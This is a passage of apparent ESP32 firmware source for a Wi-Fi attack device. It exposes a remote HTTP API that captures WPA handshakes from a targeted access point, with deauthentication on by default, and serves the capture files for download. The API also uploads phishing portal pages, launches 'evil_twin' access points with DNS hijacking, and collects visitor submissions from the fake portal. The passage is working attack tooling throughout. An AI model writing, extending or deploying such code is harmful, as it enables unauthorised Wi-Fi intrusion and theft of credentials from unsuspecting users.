        _pendingPortalAction == PendingPortalAction::None &&
        !_pendingCaptureStart && !_captureActive &&
        !portal.isRunning()) {
        // Management AP watchdog. A cold boot or Wi-Fi driver hiccup can leave
        // the beacon up while DHCP is stopped, or leave the configured AP IP
        // cleared. Repair it without requiring a power cycle.
        static uint32_t lastApHealthCheckMs = 0;
        const uint32_t now = millis();
        if (now - lastApHealthCheckMs >= 3000U) {
            lastApHealthCheckMs = now;
            const IPAddress expectedIp(192, 168, 4, 1);
            bool repaired = false;
            if (!apDhcpStarted()) {
                repaired = ensureApDhcpStarted();
            }
            if (WiFi.softAPIP() != expectedIp) {
                repaired = restoreManagementAp() && ensureApDhcpStarted();
            }
            if (repaired) {
                emitNetworkDiag(_proto, "ap_start", "watchdog_recovered",
                                nullptr, _channel);
            }
        }
    }

    if (!_running || _mode != Mode::Station) return;
    const uint32_t now = millis();
    if (now - _lastStaPollMs < STA_POLL_INTERVAL_MS) return;
    _lastStaPollMs = now;

    const bool connected = WiFi.status() == WL_CONNECTED;
    if (connected != _staConnected) {
        _staConnected = connected;
        if (_proto) {
            JsonDocument event;
            event["mode"] = "sta";
            event["connected"] = connected;
            event["ip"] = connected ? currentIp() : "";
            event["ssid"] = _ssid;
            _proto->sendEvent("network_mode_state", event);
        }
    }
}

void NetworkModeManager::appendStatus(JsonDocument& doc) {
    doc["device_id"] = _deviceId;
    doc["network_running"] = _running;
    doc["network_mode"] = modeName();
    doc["network_ssid"] = _ssid;
    doc["network_channel"] = _channel;
    doc["network_ip"] = _running ? currentIp() : "";
    doc["network_auto_start"] = _autoStart;
    doc["network_hidden"] = _hidden;
    doc["network_sta_connected"] = _staConnected;
    doc["network_api_configured"] = _apiKeyConfigured;
    doc["network_api_key_id"] = _apiKeyId;
    doc["network_api_port"] = NETWORK_API_PORT;
    doc["network_api_up"] = _running && _mode == Mode::AccessPoint && _apiServerStarted;
    doc["network_api_routes_ready"] = _apiRoutesReady;
    doc["network_ap_dhcp_up"] =
        _running && _mode == Mode::AccessPoint && apDhcpStarted();
    doc["reset_reason"] = resetReasonName(esp_reset_reason());
    doc["web_mode_active"] = _running && _mode == Mode::AccessPoint && _apiServerStarted;
    if (_running) {
        String url = "http://";
        url += currentIp();
        url += ":";
        url += String(NETWORK_API_PORT);
        doc["network_api_url"] = url;
    } else {
        doc["network_api_url"] = "";
    }
}

bool NetworkModeManager::ensureApiServer() {
    if (!_apiKeyConfigured) return false;
    if (_apiServer && _apiServerStarted && _apiRoutesReady) return true;

    // The captive portal and remote API share one AsyncWebServer/listener on
    // port 80. PortalManager owns it; network mode only registers API routes.
    _apiServer = portal.prepareSharedHttpServer();
    if (!_apiServer) return false;
    if (!_apiRoutesReady) {
        setupApiRoutes();
        _apiRoutesReady = true;
    }
    if (!portal.startSharedHttpServer()) return false;
    _apiServerStarted = true;
    return true;
}

void NetworkModeManager::sendJson(AsyncWebServerRequest* request, int code,
                                  const String& json) {
    if (!request) return;
    AsyncWebServerResponse* response = request->beginResponse(
        code, "application/json", json);
    addApiHeaders(response);
    request->send(response);
}

void NetworkModeManager::sendApiError(AsyncWebServerRequest* request, int code,
                                      const char* error) {
    String json = "{\"ok\":false,\"error\":\"";
    json += error ? error : "error";
    json += "\"}";
    sendJson(request, code, json);
}

bool NetworkModeManager::authorizeRequest(AsyncWebServerRequest* request) {
    if (!request) return false;
    if (!_running || _mode != Mode::AccessPoint || !_apiKeyConfigured) {
        sendApiError(request, 503, "api_unavailable");
        return false;
    }
    const AsyncWebHeader* header = request->getHeader("Authorization");
    if (!header) {
        sendApiError(request, 401, "unauthorized");
        return false;
    }
    String value = header->value();
    if (!value.startsWith("Bearer ")) {
        sendApiError(request, 401, "unauthorized");
        return false;
    }
    String token = value.substring(7);
    token.trim();
    uint8_t digest[32];
    mbedtls_sha256(reinterpret_cast<const unsigned char*>(token.c_str()),
                   token.length(), digest, 0);
    if (!constantTimeEqual(digest, _apiKeyHash, sizeof(digest))) {
        sendApiError(request, 401, "unauthorized");
        return false;
    }
    return true;
}

void NetworkModeManager::setupApiRoutes() {
    if (!_apiServer) return;

    _apiServer->on("/api/v1/identity", HTTP_GET, [this](AsyncWebServerRequest* request) {
        if (!_running || _mode != Mode::AccessPoint || !_apiServerStarted) {
            sendApiError(request, 503, "api_unavailable");
            return;
        }
        JsonDocument doc;
        doc["ok"] = true;
        doc["api"] = "nrsuite";
        doc["api_version"] = 1;
        doc["device_id"] = _deviceId;
        doc["web_mode_active"] = _running && _mode == Mode::AccessPoint && _apiServerStarted;
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/status", HTTP_GET, [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        JsonDocument doc;
        doc["ok"] = true;
        doc["api_version"] = 1;
        doc["auth"] = "bearer";
        doc["device_id"] = _deviceId;
        doc["fw"] = _firmwareVersion;
        doc["chip"] = _chipName;
        doc["uptime"] = millis();
        doc["heap"] = ESP.getFreeHeap();
        doc["heap_min_free"] = ESP.getMinFreeHeap();
        doc["heap_max_alloc"] = ESP.getMaxAllocHeap();
        doc["heap_largest_8bit"] = largestFreeBlock8Bit();
        appendStatus(doc);

        JsonArray features = doc["features"].to<JsonArray>();
        features.add("network_mode");
        features.add("http_api");
        features.add("http_api_status");
        features.add("http_api_network_stop");
        features.add("remote_capture_session");
        features.add("shared_http_server");

        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

#if NRSUITE_ENABLE_PORTAL
    _apiServer->on("/api/v1/remote/capture/start", HTTP_POST,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (portal.isRunning() || _pendingPortalAction != PendingPortalAction::None) {
            sendApiError(request, 409, "portal_running");
            return;
        }
        if (_captureActive || _pendingCaptureStart) {
            sendApiError(request, 409, "capture_in_progress");
            return;
        }
        uint8_t bssid[6] = {};
        const String bssidText = queryValue(request, "bssid", "");
        if (!portal_visitor::parseMac(bssidText.c_str(), bssid)) {
            sendApiError(request, 400, "invalid_bssid");
            return;
        }
        const int channelValue = queryValue(request, "channel", "6").toInt();
        if (channelValue < 1 || channelValue > 177 ||
            !isAllowedWifiChannel(static_cast<uint8_t>(channelValue))) {
            sendApiError(request, 400, "invalid_channel");
            return;
        }
        if (!ensureNetworkStorage("remote_capture_request")) {
            sendApiError(request, 500, "storage_mount_failed");
            return;
        }
        _captureChannel = static_cast<uint8_t>(channelValue);
        memcpy(_captureBssid, bssid, sizeof(_captureBssid));
        _captureTimeoutMs = static_cast<uint32_t>(constrain(
            queryValue(request, "timeout_ms", "30000").toInt(), 5000, 120000));
        _captureDeauthEnabled = queryBool(request, "deauth", true);
        _captureSessionId = esp_random();
        if (_captureSessionId == 0) _captureSessionId = 1;
        _remoteCaptureLastError[0] = '\0';
        _pendingCaptureStart = true;
        _pendingCaptureAtMs = millis();
        char handshakeId[24];
        snprintf(handshakeId, sizeof(handshakeId), "hs_%08lx",
                 static_cast<unsigned long>(_captureSessionId));
        JsonDocument doc;
        doc["ok"] = true;
        doc["capturing"] = true;
        doc["session_id"] = _captureSessionId;
        doc["handshake_id"] = handshakeId;
        doc["channel"] = _captureChannel;
        doc["timeout_ms"] = _captureTimeoutMs;
        doc["deauth"] = _captureDeauthEnabled;
        doc["reconnect_required"] = true;
        String json;
        serializeJson(doc, json);
        sendJson(request, 202, json);
    });

    _apiServer->on("/api/v1/portal/template/status", HTTP_GET,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        JsonDocument doc;
        doc["ok"] = true;
        doc["html_size"] = static_cast<uint32_t>(portal.getBufferSize());
        doc["html_expected"] = static_cast<uint32_t>(portal.getExpectedSize());
        doc["html_complete"] = portal.isComplete();
        doc["html_last_error"] = portal.getHtmlLastError();
        doc["storage_mounted"] = StorageFs::instance().mounted();
        doc["storage_users"] = StorageFs::instance().users();
        doc["storage_state"] = StorageFs::instance().stateName();
        doc["storage_error"] = StorageFs::instance().lastError();
        doc["storage_native_error"] = StorageFs::instance().lastNativeError();
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/portal/template/reset", HTTP_POST,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        const int size = queryValue(request, "size", "0").toInt();
        if (size <= 0 || size > 24 * 1024) {
            sendApiError(request, 400, "invalid_template_size");
            return;
        }
        // Remote uploads are normally followed immediately by /portal/start.
        // Mount before the AP/API workload grows, then hold until that handoff.
        if (!ensureNetworkStorage("template_reset")) {
            sendApiError(request, 500, "template_storage_mount_failed");
            return;
        }
        portal.setRemoteUploadStorageHold(true);
        if (!portal.resetHtml(static_cast<size_t>(size))) {
            portal.setRemoteUploadStorageHold(false);
            String error = "template_";
            error += portal.getHtmlLastError();
            JsonDocument doc;
            doc["ok"] = false;
            doc["error"] = error;
            doc["storage_mounted"] = StorageFs::instance().mounted();
            doc["storage_users"] = StorageFs::instance().users();
            doc["storage_state"] = StorageFs::instance().stateName();
            doc["storage_error"] = StorageFs::instance().lastError();
            doc["storage_native_error"] = StorageFs::instance().lastNativeError();
            String json;
            serializeJson(doc, json);
            sendJson(request, 500, json);
            return;
        }
        JsonDocument doc;
        doc["ok"] = true;
        doc["html_expected"] = size;
        doc["html_complete"] = false;
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/portal/template/chunk", HTTP_POST,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (!ensureNetworkStorage("template_chunk")) {
            sendApiError(request, 500, "template_storage_mount_failed");
            return;
        }
        const String data = queryValue(request, "data", "");
        if (data.length() > 4096) {
            sendApiError(request, 400, "template_chunk_too_large");
            return;
        }
        const size_t offset = static_cast<size_t>(
            queryValue(request, "offset", "0").toInt());
        const bool last = queryBool(request, "last", false);
        size_t outCap = ((data.length() + 3) / 4) * 3 + 2;
        uint8_t* outBuf = static_cast<uint8_t*>(
            heap_caps_malloc(outCap, MALLOC_CAP_8BIT));
        if (!outBuf) {
            sendApiError(request, 500, "oom");
            return;
        }
        size_t outLen = 0;
        const int decodeResult = mbedtls_base64_decode(
            outBuf,
            outCap,
            &outLen,
            reinterpret_cast<const unsigned char*>(data.c_str()),
            data.length());
        const bool accepted = decodeResult == 0 &&
            portal.setHtmlChunk(outBuf, outLen, last, offset, true);
        heap_caps_free(outBuf);
        if (!accepted) {
            sendApiError(request, 400, "template_chunk_rejected");
            return;
        }
        JsonDocument doc;
        doc["ok"] = true;
        doc["offset"] = static_cast<uint32_t>(offset);
        doc["len"] = static_cast<uint32_t>(outLen);
        doc["html_size"] = static_cast<uint32_t>(portal.getBufferSize());
        doc["html_expected"] = static_cast<uint32_t>(portal.getExpectedSize());
        doc["html_complete"] = portal.isComplete();
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/portal/capture/status", HTTP_GET,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        // Recover a PCAP retained across reboot only when the capture API is
        // actually queried; remote AP startup itself must not touch storage.
        remoteHandshakeCapture.recoverSavedFile();
        const RemoteHandshakeStatus capture = remoteHandshakeCapture.status();
        JsonDocument doc;
        doc["ok"] = true;
        doc["active"] = capture.active;
        doc["handshake_ready"] = capture.handshakeReady;
        doc["beacon_included"] = capture.beaconIncluded;
        doc["m1_seen"] = capture.m1Seen;
        doc["m2_seen"] = capture.m2Seen;
        doc["m3_seen"] = capture.m3Seen;
        doc["m4_seen"] = capture.m4Seen;
        doc["session_id"] = capture.sessionId;
        doc["frames_seen"] = capture.framesSeen;
        doc["dropped"] = capture.dropped;
        doc["file_size"] = capture.fileSize;
        doc["bssid"] = capture.bssid;
        doc["station"] = capture.station;
        doc["ssid"] = capture.ssid;
        doc["error"] = capture.error;
        doc["heap"] = ESP.getFreeHeap();
        doc["heap_min_free"] = ESP.getMinFreeHeap();
        doc["heap_max_alloc"] = ESP.getMaxAllocHeap();
        doc["heap_largest_8bit"] = largestFreeBlock8Bit();
        doc["uptime"] = millis();
        doc["reset_reason"] = resetReasonName(esp_reset_reason());
        doc["capture_session_active"] = _captureActive;
        doc["capture_last_error"] = _remoteCaptureLastError;
        doc["channel"] = _captureChannel;
        doc["timeout_ms"] = _captureTimeoutMs;
        doc["deauth"] = _captureDeauthEnabled;
        doc["started_at_ms"] = _captureStartedAtMs;
        doc["remaining_ms"] = _captureActive
            ? (_captureTimeoutMs > millis() - _captureStartedAtMs
                ? _captureTimeoutMs - (millis() - _captureStartedAtMs) : 0)
            : 0;
        if (capture.handshakeReady && capture.sessionId != 0) {
            char handshakeId[24];
            snprintf(handshakeId, sizeof(handshakeId), "hs_%08lx",
                     static_cast<unsigned long>(capture.sessionId));
            doc["handshake_id"] = handshakeId;
        } else {
            doc["handshake_id"] = "";
        }
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/remote/capture/status", HTTP_GET,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        remoteHandshakeCapture.recoverSavedFile();
        const RemoteHandshakeStatus capture = remoteHandshakeCapture.status();
        JsonDocument doc;
        doc["ok"] = true;
        doc["active"] = capture.active;
        doc["handshake_ready"] = capture.handshakeReady;
        doc["beacon_included"] = capture.beaconIncluded;
        doc["m1_seen"] = capture.m1Seen;
        doc["m2_seen"] = capture.m2Seen;
        doc["m3_seen"] = capture.m3Seen;
        doc["m4_seen"] = capture.m4Seen;
        doc["session_id"] = capture.sessionId;
        doc["frames_seen"] = capture.framesSeen;
        doc["dropped"] = capture.dropped;
        doc["file_size"] = capture.fileSize;
        doc["bssid"] = capture.bssid;
        doc["station"] = capture.station;
        doc["ssid"] = capture.ssid;
        doc["error"] = capture.error;
        doc["heap"] = ESP.getFreeHeap();
        doc["heap_min_free"] = ESP.getMinFreeHeap();
        doc["heap_max_alloc"] = ESP.getMaxAllocHeap();
        doc["heap_largest_8bit"] = largestFreeBlock8Bit();
        doc["uptime"] = millis();
        doc["reset_reason"] = resetReasonName(esp_reset_reason());
        doc["capture_session_active"] = _captureActive;
        doc["capture_last_error"] = _remoteCaptureLastError;
        doc["channel"] = _captureChannel;
        doc["timeout_ms"] = _captureTimeoutMs;
        doc["deauth"] = _captureDeauthEnabled;
        doc["started_at_ms"] = _captureStartedAtMs;
        doc["remaining_ms"] = _captureActive
            ? (_captureTimeoutMs > millis() - _captureStartedAtMs
                ? _captureTimeoutMs - (millis() - _captureStartedAtMs) : 0)
            : 0;
        if (capture.handshakeReady && capture.sessionId != 0) {
            char handshakeId[24];
            snprintf(handshakeId, sizeof(handshakeId), "hs_%08lx",
                     static_cast<unsigned long>(capture.sessionId));
            doc["handshake_id"] = handshakeId;
        } else {
            doc["handshake_id"] = "";
        }
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/remote/capture/delete", HTTP_POST,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (_captureActive || _pendingCaptureStart) {
            sendApiError(request, 409, "capture_in_progress");
            return;
        }
        remoteHandshakeCapture.clear();
        JsonDocument doc;
        doc["ok"] = true;
        doc["cleared"] = true;
        doc["heap"] = ESP.getFreeHeap();
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/remote/capture/file", HTTP_GET,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (!ensureNetworkStorage("capture_file_read")) {
            sendApiError(request, 500, "handshake_file_read_failed");
            return;
        }
        remoteHandshakeCapture.recoverSavedFile();
        const RemoteHandshakeStatus capture = remoteHandshakeCapture.status();
        if (!capture.handshakeReady || capture.fileSize == 0) {
            sendApiError(request, 409, "handshake_not_ready");
            return;
        }
        const int offsetValue = queryValue(request, "offset", "0").toInt();
        const size_t offset = offsetValue > 0
            ? static_cast<size_t>(offsetValue) : 0;
        size_t limit = static_cast<size_t>(
            queryValue(request, "limit", "2048").toInt());
        if (limit == 0 || limit > 2048) limit = 2048;
        uint8_t* buffer = static_cast<uint8_t*>(
            heap_caps_malloc(limit, MALLOC_CAP_8BIT));
        if (!buffer) {
            sendApiError(request, 500, "oom");
            return;
        }
        size_t chunkLength = 0;
        size_t totalSize = 0;
        const bool ok = remoteHandshakeCapture.readFileChunk(
            offset, limit, buffer, chunkLength, totalSize);
        if (!ok) {
            heap_caps_free(buffer);
            sendApiError(request, 500, "handshake_file_read_failed");
            return;
        }
        const size_t encodedCapacity = ((chunkLength + 2) / 3) * 4 + 8;
        char* encoded = static_cast<char*>(
            heap_caps_malloc(encodedCapacity, MALLOC_CAP_8BIT));
        if (!encoded) {
            heap_caps_free(buffer);
            sendApiError(request, 500, "oom");
            return;
        }
        size_t encodedLength = 0;
        const int result = mbedtls_base64_encode(
            reinterpret_cast<unsigned char*>(encoded), encodedCapacity,
            &encodedLength, buffer, chunkLength);
        heap_caps_free(buffer);
        if (result != 0) {
            heap_caps_free(encoded);
            sendApiError(request, 500, "base64_encode_failed");
            return;
        }
        JsonDocument doc;
        doc["ok"] = true;
        doc["offset"] = static_cast<uint32_t>(offset);
        doc["total_size"] = static_cast<uint32_t>(totalSize);
        doc["length"] = static_cast<uint32_t>(chunkLength);
        doc["eof"] = offset + chunkLength >= totalSize;
        doc["data"] = String(encoded, encodedLength);
        heap_caps_free(encoded);
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/portal/capture/file", HTTP_GET,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        remoteHandshakeCapture.recoverSavedFile();
        const RemoteHandshakeStatus capture = remoteHandshakeCapture.status();
        if (!capture.handshakeReady || capture.fileSize == 0) {
            sendApiError(request, 409, "handshake_not_ready");
            return;
        }
        const int offsetValue = queryValue(request, "offset", "0").toInt();
        const size_t offset = offsetValue > 0
            ? static_cast<size_t>(offsetValue) : 0;
        size_t limit = static_cast<size_t>(
            queryValue(request, "limit", "2048").toInt());
        if (limit == 0 || limit > 2048) limit = 2048;

        uint8_t* buffer = static_cast<uint8_t*>(
            heap_caps_malloc(limit, MALLOC_CAP_8BIT));
        if (!buffer) {
            sendApiError(request, 500, "oom");
            return;
        }
        size_t chunkLength = 0;
        size_t totalSize = 0;
        const bool ok = remoteHandshakeCapture.readFileChunk(
            offset, limit, buffer, chunkLength, totalSize);
        if (!ok) {
            heap_caps_free(buffer);
            sendApiError(request, 500, "handshake_file_read_failed");
            return;
        }
        const size_t encodedCapacity = ((chunkLength + 2) / 3) * 4 + 8;
        char* encoded = static_cast<char*>(
            heap_caps_malloc(encodedCapacity, MALLOC_CAP_8BIT));
        if (!encoded) {
            heap_caps_free(buffer);
            sendApiError(request, 500, "oom");
            return;
        }
        size_t encodedLength = 0;
        const int result = mbedtls_base64_encode(
            reinterpret_cast<unsigned char*>(encoded),
            encodedCapacity,
            &encodedLength,
            buffer,
            chunkLength);
        heap_caps_free(buffer);
        if (result != 0) {
            heap_caps_free(encoded);
            sendApiError(request, 500, "base64_encode_failed");
            return;
        }
        encoded[encodedLength] = '\0';

        JsonDocument doc;
        doc["ok"] = true;
        doc["session_id"] = capture.sessionId;
        doc["total_size"] = static_cast<uint32_t>(totalSize);
        doc["offset"] = static_cast<uint32_t>(offset);
        doc["length"] = static_cast<uint32_t>(chunkLength);
        doc["eof"] = (offset + chunkLength) >= totalSize;
        doc["data"] = String(encoded);
        heap_caps_free(encoded);
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/portal/events", HTTP_GET,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        const int sinceValue = queryValue(request, "since", "0").toInt();
        const uint32_t since = sinceValue > 0 ? static_cast<uint32_t>(sinceValue) : 0;
        size_t limit = static_cast<size_t>(
            queryValue(request, "limit", "20").toInt());
        if (limit == 0 || limit > 20) limit = 20;
        uint32_t lastId = since;
        JsonDocument doc;
        doc["ok"] = true;
        JsonArray events = doc["events"].to<JsonArray>();
        portal.appendApiEvents(events, since, limit, lastId);
        doc["count"] = events.size();
        doc["last_id"] = lastId;
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/portal/submissions", HTTP_GET,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        const int sinceValue = queryValue(request, "since", "0").toInt();
        const uint32_t since = sinceValue > 0 ? static_cast<uint32_t>(sinceValue) : 0;
        size_t limit = static_cast<size_t>(
            queryValue(request, "limit", "20").toInt());
        if (limit == 0 || limit > 20) limit = 20;
        uint32_t lastId = since;
        JsonDocument doc;
        doc["ok"] = true;
        JsonArray submissions = doc["submissions"].to<JsonArray>();
        portal.appendApiSubmissions(submissions, since, limit, lastId);
        doc["count"] = submissions.size();
        doc["last_id"] = lastId;
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/wifi/scan", HTTP_POST,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (portal.isRunning()) {
            sendApiError(request, 409, "portal_running");
            return;
        }
        if (_remoteScanRequested || _remoteScanRunning) {
            sendApiError(request, 409, "scan_in_progress");
            return;
        }
        if (!ensureNetworkStorage("remote_scan")) {
            sendApiError(request, 500, "storage_mount_failed");
            return;
        }
        const String band = queryValue(request, "band", "auto");
        WifiBandMode requestedBand = WifiBandMode::BAND_2G;
        String bandError;
        const char* bandName = band.equalsIgnoreCase("5g")
            ? "5g"
            : (band.equalsIgnoreCase("auto") ? "auto" : "2g");
        if (!wifi_band::configure(bandName, requestedBand, bandError, false)) {
            sendApiError(request, 400,
                         bandError.isEmpty() ? "unsupported_remote_band" : bandError.c_str());
            return;
        }
        _remoteScanBandMode = requestedBand;
        _remoteScanSettleMs = constrain(
            queryValue(request, "settle_ms", "900").toInt(), 250, 5000);
        _remoteScanDwellMs = static_cast<uint16_t>(constrain(
            queryValue(request, "dwell_ms", "300").toInt(), 200, 1000));
        _remoteScanError[0] = '\0';
        _remoteScanRequested = true;
        _remoteScanRequestedAtMs = millis();
        JsonDocument doc;
        doc["ok"] = true;
        doc["scanning"] = true;
        doc["band"] = wifi_channels::bandModeName(_remoteScanBandMode);
        doc["settle_ms"] = _remoteScanSettleMs;
        doc["dwell_ms"] = _remoteScanDwellMs;
        String json;
        serializeJson(doc, json);
        sendJson(request, 202, json);
    });

    _apiServer->on("/api/v1/wifi/scan/status", HTTP_GET,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        JsonDocument doc;
        doc["ok"] = true;
        doc["scanning"] = _remoteScanRequested || _remoteScanRunning;
        doc["scan_id"] = _remoteScanId;
        doc["count"] = static_cast<uint32_t>(_remoteScanCount);
        doc["error"] = _remoteScanError;
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/wifi/scan/results", HTTP_GET,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (_remoteScanRunning || _remoteScanRequested) {
            sendApiError(request, 409, "scan_in_progress");
            return;
        }
        if (_remoteScanId == 0) {
            sendApiError(request, 404, "scan_results_not_found");
            return;
        }
        const size_t offset = static_cast<size_t>(
            queryValue(request, "offset", "0").toInt());
        size_t limit = static_cast<size_t>(
            queryValue(request, "limit", "8").toInt());
        if (limit == 0 || limit > 8) limit = 8;
        JsonDocument doc;
        doc["ok"] = true;
        doc["scan_id"] = _remoteScanId;
        doc["total"] = static_cast<uint32_t>(_remoteScanCount);
        doc["offset"] = static_cast<uint32_t>(offset);
        JsonArray results = doc["results"].to<JsonArray>();
        size_t nextOffset = offset;
        const size_t chunk = appendRemoteWifiScanResults(results, offset, limit,
                                                         nextOffset);
        doc["count"] = static_cast<uint32_t>(chunk);
        doc["next_offset"] = static_cast<uint32_t>(nextOffset);
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/portal/status", HTTP_GET,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        JsonDocument doc;
        doc["ok"] = true;
        doc["portal_running"] = portal.isRunning();
        doc["portal_transition_pending"] =
            _pendingPortalAction != PendingPortalAction::None;
        doc["portal_mode"] = portal.isRunning()
            ? _activePortalMode
            : (_pendingPortalAction == PendingPortalAction::Start
                   ? _pendingPortalMode : "");
        doc["portal_session_id"] = portal.isRunning() ? _activePortalSessionId : 0;
        doc["api_events_last_id"] = portal.apiEventsLastId();
        doc["api_submissions_last_id"] = portal.apiSubmissionsLastId();
        doc["portal_last_error"] = _remotePortalLastError;
        doc["heap"] = ESP.getFreeHeap();
        doc["heap_min_free"] = ESP.getMinFreeHeap();
        doc["heap_max_alloc"] = ESP.getMaxAllocHeap();
        doc["heap_largest_8bit"] = largestFreeBlock8Bit();
        doc["uptime"] = millis();
        doc["reset_reason"] = resetReasonName(esp_reset_reason());
        doc["html_size"] = static_cast<uint32_t>(portal.getBufferSize());
        doc["html_expected"] = static_cast<uint32_t>(portal.getExpectedSize());
        doc["html_complete"] = portal.isComplete();
        doc["html_last_error"] = portal.getHtmlLastError();
        doc["handshake_attached"] = _activeHandshakeId[0] != '\0';
        doc["handshake_id"] = _activeHandshakeId;
        doc["storage_mounted"] = StorageFs::instance().mounted();
        doc["storage_users"] = StorageFs::instance().users();
        doc["storage_state"] = StorageFs::instance().stateName();
        doc["storage_error"] = StorageFs::instance().lastError();
        doc["storage_native_error"] = StorageFs::instance().lastNativeError();
        portal.appendVisitorStatus(doc);
        JsonArray visitors = doc["visitors"].to<JsonArray>();
        portal.appendVisitors(visitors);
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/portal/start", HTTP_POST,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (_pendingPortalAction != PendingPortalAction::None) {
            sendApiError(request, 409, "portal_transition_in_progress");
            return;
        }
        if (portal.isRunning()) {
            sendApiError(request, 409, "portal_already_running");
            return;
        }
        if (!portal.isHtmlReady()) {
            sendApiError(request, 409, "template_not_ready");
            return;
        }
        String ssid = queryValue(request, "ssid", "");
        ssid.trim();
        if (ssid.isEmpty() || ssid.length() > 32) {
            sendApiError(request, 400, "invalid_ssid");
            return;
        }
        const int channelValue = queryValue(request, "channel", "6").toInt();
        if (channelValue < 1 || channelValue > 177 ||
            !isAllowedWifiChannel(static_cast<uint8_t>(channelValue))) {
            sendApiError(request, 400, "invalid_channel");
            return;
        }
        uint8_t targetBssid[6] = {};
        const String bssidText = queryValue(request, "bssid", "");
        const bool hasTarget = portal_visitor::parseMac(bssidText.c_str(), targetBssid);
        if (!bssidText.isEmpty() && !hasTarget) {
            sendApiError(request, 400, "invalid_bssid");
            return;
        }
        String portalMode = queryValue(request, "mode", "portal");
        portalMode.trim();
        if (portalMode != "portal" && portalMode != "evil_twin") {
            sendApiError(request, 400, "invalid_portal_mode");
            return;
        }
        String handshakeId = queryValue(request, "handshake_id", "");
        handshakeId.trim();
        if (handshakeId.length() > 39) {
            sendApiError(request, 400, "invalid_handshake_id");
            return;
        }
        ensureNetworkStorage("portal_start");
        if (!portal.prepareStorageForStart()) {
            JsonDocument doc;
            doc["ok"] = false;
            doc["error"] = "template_storage_mount_failed";
            doc["storage_mounted"] = StorageFs::instance().mounted();
            doc["storage_users"] = StorageFs::instance().users();
            doc["storage_state"] = StorageFs::instance().stateName();
            doc["storage_error"] = StorageFs::instance().lastError();
            doc["storage_native_error"] = StorageFs::instance().lastNativeError();
            String json;
            serializeJson(doc, json);
            sendJson(request, 500, json);
            return;
        }

        snprintf(_pendingPortalSsid, sizeof(_pendingPortalSsid), "%s", ssid.c_str());
        snprintf(_pendingPortalMode, sizeof(_pendingPortalMode), "%s",
                 portalMode.c_str());
        _pendingPortalChannel = static_cast<uint8_t>(channelValue);
        _pendingPortalHasTarget = hasTarget;
        if (hasTarget) memcpy(_pendingPortalTargetBssid, targetBssid, 6);
        snprintf(_pendingHandshakeId, sizeof(_pendingHandshakeId), "%s",
                 handshakeId.c_str());
        _pendingPortalShowNotice = queryBool(request, "show_notice", false);
        _pendingPortalDnsHijack = queryBool(request, "dns_hijack", true);
        _pendingPortalIdleKickSeconds = portal_visitor::normalizeIdleKickSeconds(
            queryValue(request, "idle_kick_seconds", "120").toInt());
        _remotePortalLastError[0] = '\0';
        _pendingPortalAction = PendingPortalAction::Start;
        _pendingPortalActionAtMs = millis();

        JsonDocument doc;
        doc["ok"] = true;
        doc["starting"] = true;
        doc["portal_mode"] = _pendingPortalMode;
        doc["ssid"] = _pendingPortalSsid;
        doc["channel"] = _pendingPortalChannel;
        doc["target_bssid_required"] = false;
        doc["handshake_attached"] = _pendingHandshakeId[0] != '\0';
        doc["handshake_id"] = _pendingHandshakeId;
        doc["network_transition"] = true;
        doc["reconnect_required"] = true;
        String json;
        serializeJson(doc, json);
        sendJson(request, 202, json);
    });

    _apiServer->on("/api/v1/portal/stop", HTTP_POST,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (_pendingPortalAction != PendingPortalAction::None) {
            sendApiError(request, 409, "portal_transition_in_progress");
            return;
        }
        if (!portal.isRunning()) {
            portal.setRemoteUploadStorageHold(false);
            JsonDocument doc;
            doc["ok"] = true;
            doc["state"] = "already_stopped";
            String json;
            serializeJson(doc, json);
            sendJson(request, 200, json);
            return;
        }
        _pendingPortalAction = PendingPortalAction::Stop;
        _pendingPortalActionAtMs = millis();
        JsonDocument doc;
        doc["ok"] = true;
        doc["stopping"] = true;
        doc["network_transition"] = true;
